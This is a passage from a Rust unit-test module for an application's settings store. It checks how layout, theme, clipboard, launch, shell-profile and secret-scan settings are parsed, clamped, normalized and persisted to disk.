                "sidebarSectionOrder": ["project.agents", 7, "project.agents", "", "workspace.active"]}"#,
        )
        .unwrap();
        let mut store = SettingsStore::new(path.clone());
        let s = store.get().clone();
        assert_eq!(s.nav_bar_position, NavBarPosition::Top);
        assert_eq!(s.sidebar_side, SidebarSide::Right);
        assert_eq!(s.sidebar_width, 333);
        assert_eq!(
            s.sidebar_section_order,
            vec!["project.agents".to_owned(), "workspace.active".to_owned()],
            "non-strings, blanks and repeats are dropped"
        );
        store.set(s.clone()).unwrap();
        let again = SettingsStore::new(path.clone()).get().clone();
        assert_eq!(again.nav_bar_position, NavBarPosition::Top);
        assert_eq!(again.sidebar_side, SidebarSide::Right);
        assert_eq!(again.sidebar_width, 333);
        assert_eq!(again.sidebar_section_order, s.sidebar_section_order);

        for (width, want) in [
            (serde_json::json!(10), SIDEBAR_WIDTH_RANGE.0),
            (serde_json::json!(99999), SIDEBAR_WIDTH_RANGE.1),
            (serde_json::json!(300.4), 300),
            (serde_json::json!("wide"), DEFAULT_SIDEBAR_WIDTH),
            (serde_json::json!(null), DEFAULT_SIDEBAR_WIDTH),
        ] {
            let s: Settings =
                serde_json::from_value(serde_json::json!({ "sidebarWidth": width })).unwrap();
            assert_eq!(s.sidebar_width, want, "{width}");
        }

        fs::write(
            &path,
            r#"{"fontSize": 16, "navBarPosition": "diagonal", "sidebarSide": 2,
                "sidebarWidth": "wide", "sidebarSectionOrder": "project.agents"}"#,
        )
        .unwrap();
        let s = SettingsStore::new(path.clone()).get().clone();
        assert_eq!(s.nav_bar_position, NavBarPosition::Left);
        assert_eq!(s.sidebar_side, SidebarSide::Left);
        assert_eq!(s.sidebar_width, DEFAULT_SIDEBAR_WIDTH);
        assert!(s.sidebar_section_order.is_empty());
        assert_eq!(
            s.font_size, 16,
            "a bad layout value must not reset other fields"
        );

        let mut long = Settings {
            sidebar_section_order: (0..100).map(|i| format!("s{i}")).collect(),
            ..Settings::default()
        };
        long.sidebar_section_order
            .insert(0, "x".repeat(SIDEBAR_SECTION_ID_MAX_CHARS + 1));
        long.normalize();
        assert_eq!(long.sidebar_section_order.len(), SIDEBAR_SECTION_ORDER_MAX);
        assert_eq!(
            long.sidebar_section_order[0], "s0",
            "the oversized id is dropped"
        );
    }

    #[test]
    fn idle_projects_hide_unless_turned_off_and_it_round_trips() {
        assert!(Settings::default().sidebar_hide_idle_projects);
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        for text in [
            r#"{"fontSize": 16}"#,
            r#"{"sidebarHideIdleProjects": "no", "fontSize": 16}"#,
        ] {
            fs::write(&path, text).unwrap();
            let s = SettingsStore::new(path.clone());
            assert!(s.get().sidebar_hide_idle_projects, "{text}");
            assert_eq!(s.get().font_size, 16, "{text}");
        }
        fs::write(&path, r#"{"sidebarHideIdleProjects": false}"#).unwrap();
        let mut store = SettingsStore::new(path.clone());
        assert!(!store.get().sidebar_hide_idle_projects);
        store.set(store.get().clone()).unwrap();
        assert!(
            !SettingsStore::new(path.clone())
                .get()
                .sidebar_hide_idle_projects
        );
        let json = serde_json::to_value(Settings::default()).unwrap();
        assert_eq!(json["sidebarHideIdleProjects"], true);
    }

    #[test]
    fn successful_job_panes_close_unless_turned_off_and_it_round_trips() {
        assert!(Settings::default().close_successful_job_panes);
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        std::fs::write(&path, r#"{"fontSize": 14}"#).unwrap();
        assert!(
            SettingsStore::new(path.clone())
                .get()
                .close_successful_job_panes
        );
        std::fs::write(&path, r#"{"closeSuccessfulJobPanes": false}"#).unwrap();
        assert!(!SettingsStore::new(path).get().close_successful_job_panes);
    }

    #[test]
    fn option_as_meta_is_off_unless_turned_on_and_round_trips() {
        assert!(!Settings::default().option_as_meta);
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        // A file that never mentions it, and one holding a non-boolean.
        for text in [
            r#"{"fontSize": 16}"#,
            r#"{"optionAsMeta": "yes", "fontSize": 16}"#,
        ] {
            fs::write(&path, text).unwrap();
            let s = SettingsStore::new(path.clone());
            assert!(!s.get().option_as_meta, "{text}");
        }
        fs::write(&path, r#"{"optionAsMeta": true}"#).unwrap();
        let mut store = SettingsStore::new(path.clone());
        assert!(store.get().option_as_meta);
        store.set(store.get().clone()).unwrap();
        assert!(SettingsStore::new(path.clone()).get().option_as_meta);
        let mut off = store.get().clone();
        off.option_as_meta = false;
        store.set(off).unwrap();
        assert!(!SettingsStore::new(path).get().option_as_meta);
    }

    #[test]
    fn set_clamps_persists_and_returns_the_clamped_result() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("appconfig").join("settings.json");
        let mut store = SettingsStore::new(path.clone());

        let wanted = Settings {
            scroll_wheel_speed: 250,
            font_size: 2,
            line_height: 5.0,
            copy_on_select: true,
            ..Settings::default()
        };
        let clamped = store.set(wanted).unwrap();
        assert_eq!(clamped.scroll_wheel_speed, 6);
        assert_eq!(clamped.font_size, 10);
        assert_eq!(clamped.line_height, 1.8);
        assert!(clamped.copy_on_select);

        // Persisted: a fresh store over the same path sees the clamped values.
        let reopened = SettingsStore::new(path);
        assert_eq!(reopened.get(), &clamped);
    }

    #[test]
    fn atomic_write_leaves_valid_json_on_a_simulated_crash() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        let mut store = SettingsStore::new(path.clone());
        let good = Settings {
            font_size: 16,
            ..Settings::default()
        };
        store.set(good).unwrap();

        // Simulate a crash mid-write: the tmp file exists with the NEW
        // (here: truncated/garbage) content, but the rename never happened.
        let tmp = path.with_extension("json.tmp");
        fs::write(&tmp, r#"{"fontSize": 1"#).unwrap();

        store.reload();
        assert_eq!(store.get().font_size, 16, "old values survive the crash");
        assert!(tmp.is_file(), "the abandoned tmp is what we just wrote");
        // And the real file is still valid JSON.
        let text = fs::read_to_string(&path).unwrap();
        serde_json::from_str::<Settings>(&text).expect("settings.json stayed parseable");
    }

    #[test]
    fn clipboard_writes_defaults_to_ask() {
        assert_eq!(Settings::default().clipboard_writes, ClipboardWrites::Ask);
        let json = serde_json::to_value(Settings::default()).unwrap();
        assert_eq!(json["clipboardWrites"], "ask");
    }

    #[test]
    fn clipboard_writes_parses_the_three_words() {
        for (word, want) in [
            ("off", ClipboardWrites::Off),
            ("ask", ClipboardWrites::Ask),
            ("allow", ClipboardWrites::Allow),
        ] {
            assert_eq!(ClipboardWrites::parse(word), want);
            let s: Settings =
                serde_json::from_value(serde_json::json!({ "clipboardWrites": word })).unwrap();
            assert_eq!(s.clipboard_writes, want);
            // Round-trips through the wire form.
            let back = serde_json::to_value(&s).unwrap();
            assert_eq!(back["clipboardWrites"], word);
        }
    }

    #[test]
    fn clipboard_writes_unknown_or_missing_loads_as_ask_without_resetting_the_rest() {
        for raw in [
            serde_json::json!({ "fontSize": 16 }),
            serde_json::json!({ "fontSize": 16, "clipboardWrites": "always" }),
            serde_json::json!({ "fontSize": 16, "clipboardWrites": "ALLOW" }),
            serde_json::json!({ "fontSize": 16, "clipboardWrites": 1 }),
            serde_json::json!({ "fontSize": 16, "clipboardWrites": null }),
        ] {
            let s: Settings = serde_json::from_value(raw.clone()).unwrap();
            assert_eq!(s.clipboard_writes, ClipboardWrites::Ask, "{raw}");
            assert_eq!(
                s.font_size, 16,
                "a bad clipboardWrites must not reset other fields"
            );
        }
        assert_eq!(ClipboardWrites::parse(""), ClipboardWrites::Ask);
    }

    #[test]
    fn at_launch_defaults_to_nothing_and_parses_the_three_words() {
        assert_eq!(Settings::default().at_launch, AtLaunch::Nothing);
        let json = serde_json::to_value(Settings::default()).unwrap();
        assert_eq!(json["atLaunch"], "nothing");
        for (word, want) in [
            ("nothing", AtLaunch::Nothing),
            ("select-last", AtLaunch::SelectLast),
            ("reopen-last", AtLaunch::ReopenLast),
        ] {
            let s: Settings =
                serde_json::from_value(serde_json::json!({ "atLaunch": word })).unwrap();
            assert_eq!(s.at_launch, want);
            assert_eq!(serde_json::to_value(&s).unwrap()["atLaunch"], word);
        }
    }

    #[test]
    fn at_launch_unknown_loads_as_nothing_without_resetting_the_rest() {
        for raw in [
            serde_json::json!({ "fontSize": 16, "atLaunch": "always" }),
            serde_json::json!({ "fontSize": 16, "atLaunch": "ReopenLast" }),
            serde_json::json!({ "fontSize": 16, "atLaunch": 2 }),
            serde_json::json!({ "fontSize": 16, "atLaunch": null }),
        ] {
            let s: Settings = serde_json::from_value(raw.clone()).unwrap();
            assert_eq!(s.at_launch, AtLaunch::Nothing, "{raw}");
            assert_eq!(
                s.font_size, 16,
                "a bad atLaunch must not reset other fields"
            );
        }
    }

    #[test]
    fn theme_and_density_default_parse_and_survive_a_bad_value() {
        let d = Settings::default();
        assert_eq!(d.theme, Theme::Dark);
        assert_eq!(d.density, Density::Comfortable);
        for (word, want) in [
            ("dark", Theme::Dark),
            ("light", Theme::Light),
            ("system", Theme::System),
        ] {
            let s: Settings = serde_json::from_value(serde_json::json!({ "theme": word })).unwrap();
            assert_eq!(s.theme, want);
        }
        let s: Settings =
            serde_json::from_value(serde_json::json!({ "density": "compact" })).unwrap();
        assert_eq!(s.density, Density::Compact);
        for raw in [
            serde_json::json!({ "fontSize": 16, "theme": "neon", "density": "tiny" }),
            serde_json::json!({ "fontSize": 16, "theme": 3, "density": null }),
            serde_json::json!({ "fontSize": 16, "theme": "LIGHT", "density": "Compact" }),
        ] {
            let s: Settings = serde_json::from_value(raw.clone()).unwrap();
            assert_eq!(s.theme, Theme::Dark, "{raw}");
            assert_eq!(s.density, Density::Comfortable, "{raw}");
            assert_eq!(s.font_size, 16, "a bad theme must not reset other fields");
        }
        let wire = serde_json::to_value(Settings {
            theme: Theme::System,
            density: Density::Compact,
            ..Settings::default()
        })
        .unwrap();
        assert_eq!(wire["theme"], "system");
        assert_eq!(wire["density"], "compact");
    }

    #[test]
    fn theme_name_keeps_only_names_the_app_can_mean() {
        for good in ["", "builtin", "app", "user:Nord", "user:Solarized Dark 2"] {
            let mut s: Settings =
                serde_json::from_value(serde_json::json!({ "themeName": good })).unwrap();
            s.normalize();
            assert_eq!(s.theme_name, good);
        }
        for bad in [
            serde_json::json!("user:"),
            serde_json::json!("user:../x"),
            serde_json::json!("user:a\\b"),
            serde_json::json!("user:.hidden"),
            serde_json::json!("system"),
            serde_json::json!("file:x"),
            serde_json::json!(7),
            serde_json::json!(format!("user:{}", "x".repeat(THEME_NAME_MAX_CHARS + 1))),
        ] {
            let mut s: Settings =
                serde_json::from_value(serde_json::json!({ "themeName": bad, "fontSize": 16 }))
                    .unwrap();
            s.normalize();
            assert_eq!(s.theme_name, "", "{bad}");
            assert_eq!(s.font_size, 16);
        }
    }

    #[test]
    fn work_item_folder_is_trimmed_kept_and_defaults_to_unset() {
        assert_eq!(Settings::default().work_item_folder, "");
        let mut s: Settings =
            serde_json::from_value(serde_json::json!({ "workItemFolder": "  /work/items " }))
                .unwrap();
        s.normalize();
        assert_eq!(s.work_item_folder, "/work/items");
        let mut s: Settings =
            serde_json::from_value(serde_json::json!({ "workItemFolder": 7, "fontSize": 16 }))
                .unwrap();
        s.normalize();
        assert_eq!(s.work_item_folder, "");
        assert_eq!(s.font_size, 16);
    }

    #[test]
    fn theme_survives_a_store_reload() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        let mut store = SettingsStore::new(path.clone());
        let mut next = store.get().clone();
        next.theme = Theme::Light;
        next.density = Density::Compact;
        store.set(next).unwrap();
        let back = SettingsStore::new(path).get().clone();
        assert_eq!(back.theme, Theme::Light);
        assert_eq!(back.density, Density::Compact);
    }

    #[test]
    fn at_launch_survives_a_store_reload() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        let mut store = SettingsStore::new(path.clone());
        let mut next = store.get().clone();
        next.at_launch = AtLaunch::SelectLast;
        store.set(next).unwrap();
        assert_eq!(
            SettingsStore::new(path).get().at_launch,
            AtLaunch::SelectLast
        );
    }

    #[test]
    fn clipboard_writes_survives_a_store_reload() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        let mut store = SettingsStore::new(path.clone());
        let mut next = store.get().clone();
        next.clipboard_writes = ClipboardWrites::Off;
        store.set(next).unwrap();
        assert_eq!(
            SettingsStore::new(path).get().clipboard_writes,
            ClipboardWrites::Off
        );
    }

    #[test]
    fn editor_command_defaults_empty_trims_and_survives_a_bad_value() {
        assert_eq!(Settings::default().editor_command, "");
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        let mut store = SettingsStore::new(path.clone());
        let mut next = store.get().clone();
        next.editor_command = "  code --goto {path}:{line}:{col}\t\n".to_owned();
        let stored = store.set(next).unwrap();
        assert_eq!(stored.editor_command, "code --goto {path}:{line}:{col}");
        assert_eq!(
            SettingsStore::new(path).get().editor_command,
            "code --goto {path}:{line}:{col}"
        );

        for raw in [
            serde_json::json!({ "fontSize": 16, "editorCommand": 7 }),
            serde_json::json!({ "fontSize": 16, "editorCommand": null }),
            serde_json::json!({ "fontSize": 16, "editorCommand": ["code"] }),
        ] {
            let s: Settings = serde_json::from_value(raw.clone()).unwrap();
            assert_eq!(s.editor_command, "", "{raw}");
            assert_eq!(
                s.font_size, 16,
                "a bad editorCommand must not reset other fields"
            );
        }
    }

    #[test]
    fn wire_shape_is_camel_case() {
        let json = serde_json::to_value(Settings::default()).unwrap();
        for key in [
            "copyOnSelect",
            "scrollWheelSpeed",
            "fontSize",
            "fontFamily",
            "lineHeight",
            "syntheticPromptMarks",
            "shellProfiles",
            "defaultExecProfile",
            "agentReadyQuietMs",
            "agentStaleAfterS",
            "ctrlVPastes",
            "ctrlCCopyOnly",
            "optionAsMeta",
            "agentReapOrphans",
            "clipboardWrites",
            "atLaunch",
            "editorCommand",
            "secretScanBeforeAgents",
            "secretScanPolicy",
            "secretScanProgram",
            "secretScanConfig",
        ] {
            assert!(json.get(key).is_some(), "missing wire key {key}");
        }
        // snake_case must NOT leak onto the wire.
        assert!(json.get("copy_on_select").is_none());
        assert!(json.get("ctrl_v_pastes").is_none());
        assert!(json.get("ctrl_c_copy_only").is_none());
    }

    #[test]
    fn secret_scan_settings_default_to_automatic_and_block_and_survive_bad_values() {
        let defaults = Settings::default();
        assert_eq!(
            defaults.secret_scan_before_agents, None,
            "automatic until the user decides"
        );
        assert_eq!(defaults.secret_scan_policy, SecretScanPolicy::BlockAgents);
        assert_eq!(defaults.secret_scan_program, "");
        let json = serde_json::to_value(&defaults).unwrap();
        assert_eq!(json["secretScanBeforeAgents"], serde_json::Value::Null);
        assert_eq!(json["secretScanPolicy"], "block-agents");
        for (raw, enabled, policy) in [
            (
                serde_json::json!({"secretScanBeforeAgents": true, "secretScanPolicy": "warn"}),
                Some(true),
                SecretScanPolicy::Warn,
            ),
            (
                serde_json::json!({"secretScanBeforeAgents": false, "secretScanPolicy": "block-agents"}),
                Some(false),
                SecretScanPolicy::BlockAgents,
            ),
            (
                serde_json::json!({"secretScanBeforeAgents": "yes", "secretScanPolicy": "stop"}),
                None,
                SecretScanPolicy::BlockAgents,
            ),
            (
                serde_json::json!({"secretScanBeforeAgents": 1, "secretScanPolicy": 7, "fontSize": 16}),
                None,
                SecretScanPolicy::BlockAgents,
            ),
        ] {
            let s: Settings = serde_json::from_value(raw).unwrap();
            assert_eq!(s.secret_scan_before_agents, enabled);
            assert_eq!(s.secret_scan_policy, policy);
        }
        let mut s = Settings {
            secret_scan_program: "  C:\\tools\\gitleaks.exe \n".into(),
            ..Settings::default()
        };
        s.normalize();
        assert_eq!(s.secret_scan_program, "C:\\tools\\gitleaks.exe");
        assert_eq!(defaults.secret_scan_config, "");
        s.secret_scan_config = "  C:\\cfg\\gitleaks.toml \n".into();
        s.normalize();
        assert_eq!(s.secret_scan_config, "C:\\cfg\\gitleaks.toml");
        s.secret_scan_config = "x".repeat(SECRET_SCAN_CONFIG_MAX_CHARS + 1);
        s.normalize();
        assert_eq!(
            s.secret_scan_config, "",
            "an over-long path is dropped, not cut"
        );
        let s: Settings =
            serde_json::from_value(serde_json::json!({"secretScanConfig": 7})).unwrap();
        assert_eq!(s.secret_scan_config, "");
    }

    #[test]
    #[cfg(windows)]
    fn windows_defaults_are_the_three_profiles() {
        let profiles = platform_shell_profiles();
        let names: Vec<&str> = profiles.iter().map(|p| p.name.as_str()).collect();
        assert_eq!(
            names,
            vec!["Windows PowerShell", "Command Prompt", "Git Bash"]
        );
        assert_eq!(profiles[0].command, "powershell.exe -NoLogo");
        assert_eq!(profiles[1].command, r"C:\WINDOWS\system32\cmd.exe");
        assert!(profiles[0].enabled && profiles[1].enabled);
        // Git Bash: enabled iff the resolved path actually exists.
        assert_eq!(
            profiles[2].enabled,
            Path::new(&profiles[2].command).is_file()
        );
    }

    #[test]
    #[cfg(unix)]
    fn unix_default_is_a_single_shell_entry() {
        let profiles = platform_shell_profiles();
        assert_eq!(profiles.len(), 1);
        assert!(profiles[0].enabled);
        assert!(!profiles[0].command.is_empty());
    }

    #[test]
    fn enabled_profile_lookup_respects_the_toggle() {
        let s = Settings {
            shell_profiles: vec![
                ShellProfile {
                    name: "On".into(),
                    command: "a b".into(),
                    enabled: true,
                },
                ShellProfile {
                    name: "Off".into(),
                    command: "c".into(),
                    enabled: false,
                },
            ],
            ..Settings::default()
        };
        assert!(s.enabled_profile("On").is_some());
        assert!(
            s.enabled_profile("Off").is_none(),
            "disabled never resolves"
        );
        assert!(s.profile("Off").is_some(), "but it is still listed");
        assert!(s.enabled_profile("nope").is_none());
    }

    #[test]
    fn command_line_splits_on_whitespace() {
        assert_eq!(
            split_command_line("powershell.exe -NoLogo"),
            ("powershell.exe".to_owned(), vec!["-NoLogo".to_owned()])
        );
        assert_eq!(
            split_command_line("bash"),
            ("bash".to_owned(), Vec::<String>::new())
        );
        assert_eq!(
            split_command_line(""),
            (String::new(), Vec::<String>::new())
        );
        // Regime 2: a QUOTED program token with spaces splits correctly.
        assert_eq!(
            split_command_line(r#""C:\Program Files\Git\bin\bash.exe" -l"#),
            (
                r"C:\Program Files\Git\bin\bash.exe".to_owned(),
                vec!["-l".to_owned()]
            )
        );
    }

    /// Regime 1: the shipped Git Bash default is an UNQUOTED absolute path
    /// with spaces — the whole line naming an existing file must be the
    /// program with no args, not split at `C:\Program`.
    #[test]
    fn command_line_that_is_an_existing_file_is_the_whole_program() {
        let dir = tempfile::tempdir().unwrap();
        let sub = dir.path().join("Program Files");
        fs::create_dir(&sub).unwrap();
        let exe = sub.join("tool.exe");
        fs::write(&exe, b"x").unwrap();
        let line = exe.to_string_lossy().into_owned();
        assert_eq!(split_command_line(&line), (line.clone(), Vec::new()));
    }

    /// Delete-all is a user choice, live and across restarts — `normalize`
    /// must not resurrect the platform defaults (review finding).
    #[test]
    fn delete_all_profiles_sticks_across_set_and_reload() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        let mut store = SettingsStore::new(path.clone());
        assert!(
            !store.get().shell_profiles.is_empty(),
            "first load fills platform defaults"
        );
        let mut s = store.get().clone();
        s.shell_profiles.clear();
        let out = store.set(s).unwrap();
        assert!(
            out.shell_profiles.is_empty(),
            "delete-all must not resurrect the defaults"
        );
        let reopened = SettingsStore::new(path);
        assert!(
            reopened.get().shell_profiles.is_empty(),
            "…and the explicit empty list survives a restart"
        );
    }

    /// One half-written profile entry must degrade ALONE — before the lenient
    /// `ShellProfile` defaults, it failed the whole parse and reset every
    /// other setting (review finding).
    #[test]
    fn half_written_profile_entry_degrades_alone_not_the_whole_file() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(
            &path,
            r#"{"fontSize": 16, "shellProfiles": [
                {"name": "ok", "command": "sh"},
                {"name": "no-command"},
                {"command": "orphan.exe"}
            ]}"#,
        )
        .unwrap();
        let store = SettingsStore::new(path);
        assert_eq!(store.get().font_size, 16, "the rest of the file survives");
        let profiles = &store.get().shell_profiles;
        assert_eq!(profiles.len(), 1, "empty name/command entries are pruned");
        assert_eq!(profiles[0].name, "ok");
        assert!(profiles[0].enabled, "missing `enabled` defaults ON");
    }

    /// An identical full-struct set (the pane sends one per control
    /// interaction) must be a no-op on disk.
    #[test]
    fn unchanged_set_does_not_touch_the_file() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        let mut store = SettingsStore::new(path.clone());
        let mut s = store.get().clone();
        s.font_size = 16;
        store.set(s.clone()).unwrap();
        let before = fs::metadata(&path).unwrap().modified().unwrap();
        std::thread::sleep(std::time::Duration::from_millis(30));
        store.set(s).unwrap();
        assert_eq!(
            fs::metadata(&path).unwrap().modified().unwrap(),
            before,
            "identical set must not rewrite settings.json"
        );
    }
}
